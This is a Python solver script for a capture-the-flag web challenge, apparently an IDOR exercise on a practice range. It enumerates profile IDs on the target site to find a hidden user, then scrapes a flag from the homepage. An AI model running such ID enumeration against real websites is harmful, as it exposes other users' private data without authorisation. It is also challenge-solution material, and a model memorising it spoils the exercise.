#!/usr/bin/env python3
import argparse
import re
import sys
from html import unescape
from urllib.error import URLError
from urllib.request import Request, urlopen


DEFAULT_TARGET = "https://range.metaproblems.com/dc3bdd8c0d0d2fd9ae0edc87bc2d7674/icmpwebsite"
FLAG_RE = re.compile(r"flag:[A-Za-z0-9_{}:-]+", re.IGNORECASE)
NAME_RE = re.compile(r'<span class="middle">([^<]+)</span>')
USERNAME_RE = re.compile(r"<span>(you_are_now_a_1337_url_h4x0r)</span>")


def fetch(url):
    request = Request(url, headers={"User-Agent": "cncc-solver/1.0"})
    with urlopen(request, timeout=15) as response:
        return response.read().decode("utf-8", errors="replace")


def clean_base(target):
    return target.rstrip("/")


def find_flag_profile(base, max_id):
    for profile_id in range(1, max_id + 1):
        url = f"{base}/profile/{profile_id}/"
        try:
            body = fetch(url)
        except URLError:
            continue

        name_match = NAME_RE.search(body)
        username_match = USERNAME_RE.search(body)
        if name_match and username_match:
            return profile_id, unescape(name_match.group(1)), username_match.group(1)
    return None, None, None


def extract_homepage_flag(base):
    body = fetch(f"{base}/")
    match = FLAG_RE.search(body)
    if not match:
        raise RuntimeError("homepage did not contain a flag: placeholder")
    return match.group(0)


def main():
    parser = argparse.ArgumentParser(description="Solve ICMP Industries IDOR challenge.")
    parser.add_argument("--target", default=DEFAULT_TARGET, help="Base icmpwebsite URL")
    parser.add_argument("--max-id", type=int, default=40, help="Highest profile ID to test")
    args = parser.parse_args()

    base = clean_base(args.target)
    profile_id, name, username = find_flag_profile(base, args.max_id)
    if profile_id is None:
        print("[-] Did not find the suspicious profile", file=sys.stderr)
        return 1

    flag = extract_homepage_flag(base)
    print(f"[+] Found profile {profile_id}: {name} / {username}")
    print(f"[+] FLAG: {flag}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
